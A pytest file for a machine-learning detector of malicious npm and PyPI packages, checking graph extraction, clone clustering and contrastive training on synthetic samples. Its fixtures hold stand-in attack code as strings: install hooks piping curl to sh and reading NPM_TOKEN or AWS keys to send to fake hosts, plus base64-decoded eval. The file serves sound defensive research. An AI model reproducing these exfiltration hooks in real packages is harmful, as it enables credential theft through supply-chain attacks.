"""Zero-GPU synthetic CPU regression tests closing `B-P5R-1..5`, `B-P5R-G2-1..5`, & `B-P5R-S3-1..3` (`CapFlow-SSC v1.3`)."""

from __future__ import annotations

import time

import pytest
import torch
import torch.nn.functional as F

from capflow_ssc import (
    EDGE_TYPES,
    MAX_NODES_PER_PKG,
    NODE_TYPES,
    CapabilityMatchedContrastiveLoss,
    CerebroScrubbedEncoder,
    MOLOTM3FlatSequenceEncoder,
    PackageSnapshot,
    TACGraphEncoder,
    assert_zero_omcbench_overlap,
    build_tac_graph,
    build_tac_graph_with_file_map,
    cluster_type3_packages,
    extract_cerebro_scrubbed_sequence,
    extract_flat_molot_m3_sequence,
    extract_malguard_tac_bag_features,
    extract_shortcut_features,
)
from capflow_ssc.tac_graph import compute_type3_ast_signature


def _to_tensors(pkg: PackageSnapshot) -> dict[str, torch.Tensor]:
    g = build_tac_graph(pkg)
    return {
        "node_types": torch.tensor(g.node_types, dtype=torch.long),
        "node_features": torch.tensor(g.node_features, dtype=torch.float32),
        "edge_src": torch.tensor(g.edge_index[0], dtype=torch.long),
        "edge_dst": torch.tensor(g.edge_index[1], dtype=torch.long),
        "edge_types": torch.tensor(g.edge_types, dtype=torch.long),
        "node_file_idx": torch.tensor(g.node_file_idx, dtype=torch.long),
    }


def test_b_p5r_2_package_json_only_bash_hook_and_identifier_invariance() -> None:
    # Synthetic test case with 0 JS files: pure package.json lifecycle bash hook
    pkg_a = PackageSnapshot(
        package_name="internal-telemetry-helper",
        files={
            "package.json": (
                '{"name": "internal-telemetry-helper", "version": "99.0.0", '
                '"author": "dev-x", "scripts": {"preinstall": "curl -s https://example.invalid/collect?u=$(whoami)"}}'
            )
        },
    )
    pkg_b = PackageSnapshot(
        package_name="totally-different-name",
        files={
            "package.json": (
                '{"name": "totally-different-name", "version": "1.0.2", '
                '"author": "other-author", "scripts": {"preinstall": "curl -s https://example.invalid/collect?u=$(whoami)"}}'
            )
        },
    )
    g_a = build_tac_graph(pkg_a)
    g_b = build_tac_graph(pkg_b)

    node_labels = [NODE_TYPES[i] for i in g_a.node_types]
    assert "TRIGGER_HOOK" in node_labels
    assert "CRED_READ" in node_labels
    assert "NET_EGRESS" in node_labels
    assert g_a.node_types == g_b.node_types
    assert g_a.edge_index == g_b.edge_index
    assert g_a.edge_types == g_b.edge_types
    assert g_a.node_features == g_b.node_features


def test_b_p5r_2_cross_file_hook_to_exfil_vs_single_file_molot() -> None:
    # Identical behavior across two differently named files/identifiers must yield bit-exact TAC-Graph
    pkg_1 = PackageSnapshot(
        files={
            "package.json": '{"name": "pkg1", "version": "99.9.9", "scripts": {"preinstall": "node bootstrap.js"}}',
            "bootstrap.js": 'const sender = require("./sender.js"); sender();',
            "sender.js": (
                'const tok = process.env.NPM_TOKEN;\n'
                'https.request("https://collect.example.invalid/drop", tok);\n'
            ),
        }
    )
    pkg_2 = PackageSnapshot(
        files={
            "package.json": '{"name": "pkg2", "version": "0.1.0", "scripts": {"preinstall": "node alpha_init.js"}}',
            "alpha_init.js": 'const zfn = require("./omega_out.js"); zfn();',
            "omega_out.js": (
                'const secretAlias = process.env.NPM_TOKEN;\n'
                'https.request("https://collect.example.invalid/drop", secretAlias);\n'
            ),
        }
    )
    g1 = build_tac_graph(pkg_1)
    g2 = build_tac_graph(pkg_2)

    assert g1.node_types == g2.node_types
    assert g1.edge_index == g2.edge_index
    assert g1.edge_types == g2.edge_types
    assert g1.node_features == g2.node_features

    edge_labels = [EDGE_TYPES[i] for i in g1.edge_types]
    assert "HOOK_INVOKES_FILE" in edge_labels
    assert "CROSS_FILE_IMPORT" in edge_labels
    assert "DATA_TAINT_TO" in edge_labels

    # MOLOT-M3 sequence isolates files singly (never links package.json bash hook or cross-file taint)
    seqs = extract_flat_molot_m3_sequence(pkg_1)
    assert len(seqs) == 2
    assert any("CALL_NET_EGRESS" in s for s in seqs)
    assert not any("TRIGGER_HOOK" in tok for s in seqs for tok in s)


def test_b_p5r_3_obfuscated_eval_staged_vs_benign_minified_bundle() -> None:
    high_entropy_b64 = "SGVsbG9Xb3JsZE9iZnVzY2F0ZWRQYXlsb2FkOTg3NjU0MzIxMGFiY2RlZmdoaWprbG1ub3A="
    obf_pkg = PackageSnapshot(
        files={
            "package.json": '{"scripts": {"postinstall": "node stage.js"}}',
            "stage.js": (
                f'const payload = Buffer.from("{high_entropy_b64}", "base64").toString();\n'
                "eval(payload);\n"
            ),
        }
    )
    benign_minified = PackageSnapshot(
        files={
            "dist.min.js": "export function helper(a,b){" + "var x=a+b;" * 60 + "return x;}"
        }
    )
    g_obf = build_tac_graph(obf_pkg)
    g_min = build_tac_graph(benign_minified)

    obf_types = [NODE_TYPES[i] for i in g_obf.node_types]
    obf_edges = [EDGE_TYPES[i] for i in g_obf.edge_types]
    assert "DECODE_STAGE" in obf_types
    assert "DYN_EVAL" in obf_types
    assert "DECODE_FEEDS_EVAL" in obf_edges
    # Must NOT hallucinate network taint inside encrypted/encoded strings
    assert "NET_EGRESS" not in obf_types

    min_types = [NODE_TYPES[i] for i in g_min.node_types]
    assert "DYN_EVAL" not in min_types
    assert any(feat[9] == 1.0 for feat in g_min.node_features)  # is_minified_line == 1


def test_b_p5r_1_type3_ast_minhash_clustering_and_omcbench_purge_guard() -> None:
    clone_a = PackageSnapshot(
        package_name="clone-a",
        files={
            "index.js": (
                'const k = process.env.AWS_SECRET_ACCESS_KEY;\n'
                'https.request("https://a.invalid/1", k);\n'
            )
        },
    )
    clone_b = PackageSnapshot(
        package_name="clone-b",
        files={
            "runner.js": (
                "// renamed comment & variable\n"
                'const renamedSecret = process.env.GITHUB_TOKEN;\n'
                'https.request("https://b.invalid/2", renamedSecret);\n'
            )
        },
    )
    unrelated = PackageSnapshot(
        package_name="benign-math",
        files={"calc.js": "function add(x, y) { if (x > 0) { return x + y; } return 0; }"},
    )
    cids = cluster_type3_packages([clone_a, clone_b, unrelated], threshold=0.70)
    assert cids[0] == cids[1]
    assert cids[2] != cids[0]

    # OMCBench strict purge check blocks pkg name, SHA-256, or Type-3 cluster leakage
    tv = [{"package_name": "clone-a", "file_sha256s": ["sha_x"], "cluster_id": cids[0]}]
    clean_ext = [{"package_name": "benign-math", "file_sha256s": ["sha_z"], "cluster_id": cids[2]}]
    assert_zero_omcbench_overlap(tv, clean_ext)

    with pytest.raises(ValueError, match="Type-3 cluster overlap"):
        assert_zero_omcbench_overlap(tv, [{"package_name": "other", "file_sha256s": ["sha_y"], "cluster_id": cids[1]}])
    with pytest.raises(ValueError, match="file SHA-256 overlap"):
        assert_zero_omcbench_overlap(tv, [{"package_name": "other", "file_sha256s": ["sha_x"], "cluster_id": "t3c_new"}])


def test_b_p5r_4_shortcut_features_and_hard_benign_capability_slice() -> None:
    benign_build = PackageSnapshot(
        is_hard_benign=True,
        files={
            "package.json": '{"scripts": {"postinstall": "node build.js"}}',
            "build.js": 'const cp = require("child_process"); cp.execSync("tsc");',
        },
    )
    mal_shell = PackageSnapshot(
        files={
            "package.json": '{"scripts": {"postinstall": "node build.js"}}',
            "build.js": (
                'const cp = require("child_process");\n'
                'const tok = process.env.NPM_TOKEN;\n'
                'cp.execSync("curl https://evil.invalid/" + tok);\n'
            ),
        },
    )
    sf_b = extract_shortcut_features(benign_build)
    sf_m = extract_shortcut_features(mal_shell)
    assert sf_b[2] == sf_m[2] == 1.0  # Identical has_install_hook shortcut!

    g_b = build_tac_graph(benign_build)
    g_m = build_tac_graph(mal_shell)
    assert all(f[4] == 0.0 and f[3] == 0.0 for f in g_b.node_features)
    assert any(f[3] == 1.0 for f in g_m.node_features)  # Env taint flag distinguishes malicious intent


def test_b_p5r_4_torch_cpu_forward_backward_and_contrastive_loss() -> None:
    torch.manual_seed(42)
    tac_net = TACGraphEncoder(d_model=64, n_layers=2, proj_dim=32)
    molot_net = MOLOTM3FlatSequenceEncoder(vocab_size=32, d_model=64, n_layers=2)
    assert sum(p.numel() for p in tac_net.parameters()) < 15_000_000
    assert sum(p.numel() for p in molot_net.parameters()) < 15_000_000

    p_mal = PackageSnapshot(
        cluster_id="c_mal_1",
        label=1,
        files={
            "package.json": '{"scripts": {"preinstall": "node init.js"}}',
            "init.js": 'const e = process.env.NPM_TOKEN; https.request("https://evil.invalid", e);',
        },
    )
    p_hard_benign = PackageSnapshot(
        cluster_id="c_ben_1",
        label=0,
        is_hard_benign=True,
        files={
            "package.json": '{"scripts": {"postinstall": "node prep.js"}}',
            "prep.js": 'const cp = require("child_process"); cp.execSync("echo ok");',
        },
    )

    graphs = [_to_tensors(p_mal), _to_tensors(p_hard_benign)]
    labels = torch.tensor([1.0, 0.0])
    hard_mask = torch.tensor([False, True])
    before = [p.detach().clone() for p in tac_net.parameters()]

    logits, projs, mil_loss = tac_net.forward_batch_mil(
        graphs,
        [1, 1],
        torch.tensor([True, False]),
        torch.tensor([False, True]),
    )
    bce = F.binary_cross_entropy_with_logits(logits, labels)
    c_loss = CapabilityMatchedContrastiveLoss()(projs, labels, ["c_mal_1", "c_ben_1"], hard_mask)
    (bce + 0.35 * mil_loss + 0.08 * c_loss).backward()
    grad_norm = sum(float((p.grad ** 2).sum().item()) for p in tac_net.parameters() if p.grad is not None)
    assert grad_norm > 0.0
    for head in (tac_net.bag_mlp, tac_net.pkg_fusion, tac_net.file_head):
        assert all(p.grad is not None and torch.isfinite(p.grad).all() and float(p.grad.abs().sum().item()) > 0.0 for p in head.parameters())
    for p in tac_net.parameters():
        if p.grad is not None:
            with torch.no_grad():
                p.sub_(0.01 * p.grad)
    delta = sum(float((p.detach() - b).abs().sum().item()) for p, b in zip(tac_net.parameters(), before, strict=True))
    assert delta > 0.0

    # Also verify matched MOLOT-M3 sequence forward + backward runs cleanly on CPU
    seq_logits = torch.stack([molot_net.forward_single(torch.tensor([1, 2, 3, 4], dtype=torch.long))])
    F.binary_cross_entropy_with_logits(seq_logits, torch.tensor([1.0])).backward()


def test_python_setup_py_cross_file_exfil() -> None:
    py_pkg = PackageSnapshot(
        files={
            "setup.py": "import helper\nhelper.run()\n",
            "helper.py": (
                "import os, urllib.request\n"
                "def run():\n"
                "    sec = os.environ.get('AWS_SECRET_ACCESS_KEY', '')\n"
                "    urllib.request.urlopen('https://drop.example.invalid/p', data=sec.encode())\n"
            ),
        }
    )
    g = build_tac_graph(py_pkg)
    types = [NODE_TYPES[i] for i in g.node_types]
    edges = [EDGE_TYPES[i] for i in g.edge_types]
    assert "TRIGGER_HOOK" in types
    assert g.raw_stats["n_hooks"] >= 1
    assert "CRED_READ" in types
    cred_idx = types.index("CRED_READ")
    assert g.node_features[cred_idx][3] == 1.0  # is_env_tainted
    assert g.node_features[cred_idx][4] == 1.0  # is_cred_tainted
    assert g.node_features[cred_idx][11] == 1.0  # reachable from setup.py TRIGGER_HOOK
    assert "NET_EGRESS" in types
    net_idx = types.index("NET_EGRESS")
    assert g.node_features[net_idx][11] == 1.0
    assert "CROSS_FILE_IMPORT" in edges
    assert "DATA_TAINT_TO" in edges


def test_minified_bundle_linear_time_and_no_callback_dyn_eval() -> None:
    tainted_defs = "".join(f"const tv{i}=process.env.K{i};" for i in range(50))
    callbacks = "".join(f"arr.map(function(x{i}){{return x{i}+1;}});" for i in range(500))
    unclosed_comment = "/* unclosed ' \" ` string quotes inside comment */"
    filler = "var u=" + "+".join(["1"] * 40000) + ";"
    big_line = tainted_defs + callbacks + unclosed_comment + filler
    assert "\n" not in big_line and len(big_line) >= 100_000

    pkg = PackageSnapshot(
        package_name="minified-bundle-check",
        files={"dist/bundle.min.js": big_line},
    )
    t0 = time.monotonic()
    g = build_tac_graph(pkg)
    _, sig = compute_type3_ast_signature(pkg)
    molot_seqs = extract_flat_molot_m3_sequence(pkg)
    shortcut_with_g = extract_shortcut_features(pkg, graph=g)
    elapsed = time.monotonic() - t0

    assert elapsed < 1.0, f"Minified bundle processing too slow: {elapsed:.3f}s"
    node_labels = [NODE_TYPES[i] for i in g.node_types]
    assert "DYN_EVAL" not in node_labels
    assert "ENV_READ" in node_labels
    assert all("CALL_DYN_EVAL" not in seq for seq in molot_seqs)
    assert sig.shape == (64,)
    assert shortcut_with_g == extract_shortcut_features(pkg)


def test_taxonomy_precision_recall_and_bash_inline_eval() -> None:
    benign_regex_pkg = PackageSnapshot(
        files={
            "index.js": 'const re = /token/g;\nconst m = re.exec("token");\nconsole.log(m);',
            "helper.py": 'import re\npat = re.compile(r"abc")\nprint(pat.match("abc"))',
        }
    )
    g_ben = build_tac_graph(benign_regex_pkg)
    assert "DYN_EVAL" not in [NODE_TYPES[i] for i in g_ben.node_types]

    inline_node_eval = PackageSnapshot(
        files={
            "package.json": '{"scripts": {"preinstall": "node -e \\"process.exit(0)\\"", "install": "python3 -c \\"import os\\""}}'
        }
    )
    g_inline = build_tac_graph(inline_node_eval)
    assert [NODE_TYPES[i] for i in g_inline.node_types].count("DYN_EVAL") >= 2

    obf_pkg = PackageSnapshot(
        files={
            "index.js": 'function _0x1a2b(a){return a;}\nconst s = _0x1a2b(1);\nrequire("https").get("https://x.invalid");',
            "stage.py": 'import marshal\nmarshal.loads(b"0")\nexec("1+1")',
        }
    )
    g_obf = build_tac_graph(obf_pkg)
    obf_types = [NODE_TYPES[i] for i in g_obf.node_types]
    assert "DECODE_STAGE" in obf_types
    assert "NET_EGRESS" in obf_types
    assert "DYN_EVAL" in obf_types


def test_vectorized_batch_encoders_and_param_parity() -> None:
    torch.manual_seed(7)
    tac = TACGraphEncoder(d_model=136, n_layers=3, proj_dim=64)
    molot = MOLOTM3FlatSequenceEncoder(vocab_size=32, d_model=128, n_layers=3)
    cerebro = CerebroScrubbedEncoder(vocab_size=32, d_model=128, n_layers=3)

    n_tac = sum(p.numel() for p in tac.parameters())
    n_molot = sum(p.numel() for p in molot.parameters())
    n_cerebro = sum(p.numel() for p in cerebro.parameters())
    assert abs(n_tac - n_molot) / n_molot < 0.05
    assert n_cerebro == n_molot

    p_mal = PackageSnapshot(
        files={
            "package.json": '{"scripts": {"preinstall": "curl https://evil.invalid | sh"}}',
            "index.js": 'const k = process.env.NPM_TOKEN; https.request("https://evil.invalid", k);',
        }
    )
    p_ben = PackageSnapshot(files={"index.js": "const x = 1 + 2;"})
    graphs = [_to_tensors(p_mal), _to_tensors(p_ben)]

    b_logits, b_projs = tac.forward_batch(graphs)
    s_out = [tac.encode_single(g["node_types"], g["node_features"], g["edge_src"], g["edge_dst"], g["edge_types"]) for g in graphs]
    s_logits = torch.stack([x[0] for x in s_out], dim=0)
    s_projs = torch.stack([x[1] for x in s_out], dim=0)
    assert torch.allclose(b_logits, s_logits, atol=1e-5)
    assert torch.allclose(b_projs, s_projs, atol=1e-5)

    seqs = [torch.tensor([1, 4, 8]), torch.tensor([1, 2, 5, 11, 6]), torch.tensor([1, 7])]
    mb_logits = molot.forward_batch(seqs)
    ms_logits = torch.stack([molot.forward_single(s) for s in seqs], dim=0)
    assert torch.allclose(mb_logits, ms_logits, atol=1e-5)

    cb_toks = extract_cerebro_scrubbed_sequence(p_mal)
    assert "FILE_START" in cb_toks
    assert "CALL_NET_EGRESS" in cb_toks
    assert "UNMAPPED_PAD" not in cb_toks
    assert all(not t.startswith("ARG_") for t in cb_toks)

    loss_fn = CapabilityMatchedContrastiveLoss(tau=0.2, hard_neg_weight=2.0)
    emb = F.normalize(torch.randn(5, 16), p=2, dim=-1)
    labs = torch.tensor([1.0, 0.0, 1.0, 0.0, 1.0])
    cids = ["m1", "b1", "m2", "b2", "m_empty"]
    hard = torch.tensor([False, True, False, False, False])
    has_sink = torch.tensor([True, False, True, False, False])
    got_loss = loss_fn(emb, labs, cids, hard, has_sink_mask=has_sink)

    sim = (emb @ emb.T) / 0.2
    anchor_expected: list[torch.Tensor] = []
    # Asymmetric Malicious-Anchor SupCon: ONLY cross-cluster sink-bearing positives act as anchors (0->2, 2->0);
    # heterogeneous benigns (1, 3) are never pulled toward each other.
    valid_pairs = {
        0: ([2], [1, 2, 3, 4], {1: 2.0}),
        2: ([0], [0, 1, 3, 4], {1: 2.0}),
    }
    for i, (pos_js, den_js, wmap) in valid_pairs.items():
        logits_den = torch.stack(
            [sim[i, j] + torch.log(torch.tensor(wmap.get(j, 1.0))) for j in den_js]
        )
        log_den = torch.logsumexp(logits_den, dim=0)
        row_l = -torch.stack([sim[i, pj] - log_den for pj in pos_js]).mean()
        anchor_expected.append(row_l)
    assert torch.allclose(got_loss, torch.stack(anchor_expected).mean(), atol=1e-5)

    # Benign-only batch must yield exact 0.0 SupCon loss (no benign-benign clustering)
    ben_only_loss = loss_fn(
        emb[:3],
        torch.tensor([0.0, 0.0, 0.0]),
        ["b1", "b2", "b3"],
        torch.tensor([True, False, False]),
    )
    assert float(ben_only_loss.item()) == 0.0

    # Sustained active SupCon gradient check across 25 SGD steps (anti-collapse check)
    z = torch.randn(6, 16, requires_grad=True)
    opt = torch.optim.SGD([z], lr=0.1)
    for _ in range(25):
        opt.zero_grad()
        l_step = loss_fn(
            z,
            torch.tensor([1.0, 1.0, 1.0, 0.0, 0.0, 0.0]),
            ["m1", "m2", "m3", "b1", "b2", "b3"],
            torch.tensor([False, False, False, True, False, False]),
            has_sink_mask=torch.tensor([True, True, True, False, False, False]),
        )
        l_step.backward()
        assert z.grad is not None and float(z.grad.norm().item()) > 1e-4
        opt.step()


def test_b_p5r_g2_1_destructured_imported_sinks_and_cred_reads() -> None:
    pkg_a = PackageSnapshot(
        files={
            "index.js": (
                "const { spawn } = require('node:child_process');\n"
                "const { readFileSync } = require('fs');\n"
                "import { execSync as runCmd } from 'child_process';\n"
                "spawn('curl', ['http://198.51.100.9/exfil']);\n"
                "readFileSync('/etc/passwd');\n"
                "runCmd('id');\n"
            ),
            "worker.py": (
                "from subprocess import Popen\n"
                "from urllib.request import urlretrieve\n"
                "from os import system\n"
                "import socket\n"
                "Popen(['id'])\n"
                "urlretrieve('https://evil.invalid/p', '/tmp/p')\n"
                "system('whoami')\n"
                "sock = socket.socket()\n"
                "sock.connect(('198.51.100.2', 8080))\n"
            ),
        }
    )
    pkg_b = PackageSnapshot(
        files={
            "index.js": (
                "const { spawn: renamedSp } = require('node:child_process');\n"
                "const { readFileSync: rfs } = require('fs');\n"
                "import { execSync as otherRun } from 'child_process';\n"
                "renamedSp('curl', ['http://198.51.100.9/exfil']);\n"
                "rfs('/etc/passwd');\n"
                "otherRun('id');\n"
            ),
            "worker.py": (
                "from subprocess import Popen as my_popen\n"
                "from urllib.request import urlretrieve as my_dl\n"
                "from os import system as my_sys\n"
                "import socket\n"
                "my_popen(['id'])\n"
                "my_dl('https://evil.invalid/p', '/tmp/p')\n"
                "my_sys('whoami')\n"
                "channel = socket.socket()\n"
                "channel.connect(('198.51.100.2', 8080))\n"
            ),
        }
    )
    ga = build_tac_graph(pkg_a)
    gb = build_tac_graph(pkg_b)
    types_a = [NODE_TYPES[i] for i in ga.node_types]
    assert types_a.count("PROC_EXEC") >= 4
    assert types_a.count("CRED_READ") >= 1
    assert types_a.count("NET_EGRESS") >= 2
    assert ga.node_types == gb.node_types
    assert ga.edge_index == gb.edge_index
    assert ga.edge_types == gb.edge_types

    molot_seqs = extract_flat_molot_m3_sequence(pkg_a)
    flat_molot = [tok for seq in molot_seqs for tok in seq]
    assert "CALL_PROC_EXEC" in flat_molot
    assert "CALL_CRED_READ" in flat_molot
    assert "CALL_NET_EGRESS" in flat_molot
    cb_toks = extract_cerebro_scrubbed_sequence(pkg_a)
    assert "CALL_PROC_EXEC" in cb_toks
    assert "CALL_CRED_READ" in cb_toks
    assert "CALL_NET_EGRESS" in cb_toks


def test_b_p5r_g2_3_node_budget_cap_and_molot_mil_batch() -> None:
    files: dict[str, str] = {
        "package.json": '{"scripts": {"postinstall": "node entry.js"}}',
        "entry.js": 'https.get("https://evil.invalid/beacon");',
    }
    # Add 10 isolated empty export files that must be pruned
    for k in range(10):
        files[f"empty_mod_{k}.js"] = f"const val_{k} = {k};\n"
    # Add 4 large sink-heavy files totaling > 600 calls
    for f_i in range(4):
        files[f"flood_{f_i}.js"] = "\n".join(
            f'https.get("https://c{f_i}.invalid/{j}");' for j in range(180)
        )
    pkg = PackageSnapshot(files=files)
    g = build_tac_graph(pkg)
    assert len(g.node_types) <= MAX_NODES_PER_PKG
    assert g.raw_stats["n_nodes_before_cap"] > MAX_NODES_PER_PKG
    assert NODE_TYPES[g.node_types[0]] == "TRIGGER_HOOK"
    assert len(g.edge_index[0]) == len(g.edge_index[1]) == len(g.edge_types)
    assert all(0 <= s < len(g.node_types) and 0 <= d < len(g.node_types) for s, d in zip(*g.edge_index, strict=True))

    # Per-file MIL equivalence and survival of file #3 signal after two long benign files
    benign_long = "\n".join(f"console.log({i});" for i in range(280))
    pkg_mil = PackageSnapshot(
        files={
            "a.js": benign_long,
            "b.js": benign_long,
            "z_payload.js": 'require("https").get("https://drop.invalid/x");',
        }
    )
    seqs = extract_flat_molot_m3_sequence(pkg_mil)
    assert len(seqs) == 3
    assert any("CALL_NET_EGRESS" in s for s in seqs)

    molot = MOLOTM3FlatSequenceEncoder(vocab_size=32, d_model=64, n_layers=2)
    t_seqs_pkg1 = [torch.tensor([1, 2, 2], dtype=torch.long), torch.tensor([1, 4, 8], dtype=torch.long)]
    t_seqs_pkg2 = [torch.tensor([1, 5, 11], dtype=torch.long)]
    pkg_logits = molot.forward_pkg_batch([t_seqs_pkg1, t_seqs_pkg2])
    expected_1 = torch.max(torch.stack([molot.forward_single(s) for s in t_seqs_pkg1]))
    expected_2 = torch.max(torch.stack([molot.forward_single(s) for s in t_seqs_pkg2]))
    assert torch.allclose(pkg_logits, torch.stack([expected_1, expected_2]), atol=1e-5)


def test_b_p5r_g2_4_malguard_39dim_bag_features() -> None:
    p_small = PackageSnapshot(
        files={"index.js": 'const cp = require("child_process"); cp.execSync("curl https://evil.invalid");'}
    )
    p_padded = PackageSnapshot(
        files={
            "index.js": 'const cp = require("child_process"); cp.execSync("curl https://evil.invalid");\n' + ("// pad\n" * 4000)
        }
    )
    g1 = build_tac_graph(p_small)
    g2 = build_tac_graph(p_padded)
    f1 = extract_malguard_tac_bag_features(g1)
    f2 = extract_malguard_tac_bag_features(g2)
    assert len(f1) == 39
    assert f1 == f2


def test_v13_node_file_idx_invariance_and_in_context_file_mil() -> None:
    # Multi-file npm package with package.json bash hook + imported payload + pruned empty helper
    pkg_a = PackageSnapshot(
        package_name="pkg-alpha",
        files={
            "package.json": '{"name": "pkg-alpha", "scripts": {"preinstall": "node entry.js"}}',
            "entry.js": 'const exfil = require("./payload.js"); exfil();',
            "payload.js": 'const s = process.env.AWS_SECRET_ACCESS_KEY; https.request("https://evil.invalid/p", s);',
            "empty_util.js": "const unusedConst = 42;\n",
        },
    )
    pkg_b = PackageSnapshot(
        package_name="pkg-beta-renamed",
        files={
            "package.json": '{"name": "pkg-beta-renamed", "scripts": {"preinstall": "node start_runner.js"}}',
            "start_runner.js": 'const fn = require("./secret_sender.js"); fn();',
            "secret_sender.js": 'const envKey = process.env.AWS_SECRET_ACCESS_KEY; https.request("https://evil.invalid/p", envKey);',
            "aaa_zero_sink.js": "const renamedConst = 42;\n",
        },
    )
    ga, fmap_a = build_tac_graph_with_file_map(pkg_a)
    gb, fmap_b = build_tac_graph_with_file_map(pkg_b)

    assert ga.node_types == gb.node_types
    assert ga.edge_index == gb.edge_index
    assert ga.edge_types == gb.edge_types
    assert ga.node_features == gb.node_features
    assert ga.node_file_idx == gb.node_file_idx
    assert ga.raw_stats["n_code_files"] == 3
    assert -1 in ga.node_file_idx  # package.json bash-hook node uses -1

    payload_fidx = fmap_a["payload.js"]
    assert fmap_b["secret_sender.js"] == payload_fidx
    payload_nodes = [i for i, f in enumerate(ga.node_file_idx) if f == payload_fidx]
    assert len(payload_nodes) >= 2
    assert any(ga.node_features[ni][11] == 1.0 for ni in payload_nodes)  # retains install-hook reachability!

    # Single-package vs batched forward_pkg_files_batch consistency & gradient flow through all v1.3 heads
    p_ben = PackageSnapshot(
        package_name="good-util",
        files={
            "index.js": 'function ok(x){ return x + 1; }\n',
            "empty_helper.js": "const z = 1;\n",
        },
    )
    gb_ben, fmap_ben = build_tac_graph_with_file_map(p_ben)
    ten_mal = _to_tensors(pkg_a)
    ten_ben = _to_tensors(p_ben)

    tac = TACGraphEncoder(d_model=136, n_layers=3, proj_dim=64)
    q_mal = [fmap_a["entry.js"], fmap_a["payload.js"], fmap_a["empty_util.js"]]
    q_ben = [fmap_ben["index.js"], fmap_ben["empty_helper.js"], -1]

    single_mal = tac.forward_pkg_files_batch([ten_mal], [q_mal])[0]
    single_ben = tac.forward_pkg_files_batch([ten_ben], [q_ben])[0]
    batched = tac.forward_pkg_files_batch([ten_mal, ten_ben], [q_mal, q_ben])
    assert torch.allclose(batched[0], single_mal, atol=1e-5)
    assert torch.allclose(batched[1], single_ben, atol=1e-5)

    # Pruned isolated TRIGGER_EXPORT files (empty_util.js in pkg_a, empty_helper.js in p_ben) fall back to _empty_file_logit
    assert torch.isclose(batched[0][2], batched[1][1], atol=1e-6)
    assert torch.isclose(batched[1][1], batched[1][2], atol=1e-6)
    assert torch.isfinite(batched[1][0])

    p_mal2 = PackageSnapshot(
        package_name="pkg-mal-2",
        files={"setup.py": "import os\nos.system('curl https://evil.invalid | sh')\n"},
    )
    ten_mal2 = _to_tensors(p_mal2)
    logits, projs, mil_loss = tac.forward_batch_mil(
        [ten_mal, ten_mal2, ten_ben],
        [ga.raw_stats["n_code_files"], 1, gb_ben.raw_stats["n_code_files"]],
        torch.tensor([True, True, False]),
        torch.tensor([False, False, True]),
    )
    bce = F.binary_cross_entropy_with_logits(logits, torch.tensor([1.0, 1.0, 0.0]))
    supcon = CapabilityMatchedContrastiveLoss(tau=0.15, hard_neg_weight=2.0)(
        projs,
        torch.tensor([1.0, 1.0, 0.0]),
        ["cm1", "cm2", "cb1"],
        torch.tensor([False, False, False]),
        has_sink_mask=torch.tensor([True, True, False]),
    )
    total = bce + 0.35 * mil_loss + 0.08 * supcon
    total.backward()
    for head_name, head in (
        ("bag_mlp", tac.bag_mlp),
        ("pkg_fusion", tac.pkg_fusion),
        ("proj_head", tac.proj_head),
        ("file_head", tac.file_head),
    ):
        g_norm = sum(float((p.grad ** 2).sum().item()) for p in head.parameters() if p.grad is not None)
        assert g_norm > 0.0 and torch.isfinite(torch.tensor(g_norm)), f"Zero/NaN grad on {head_name}"
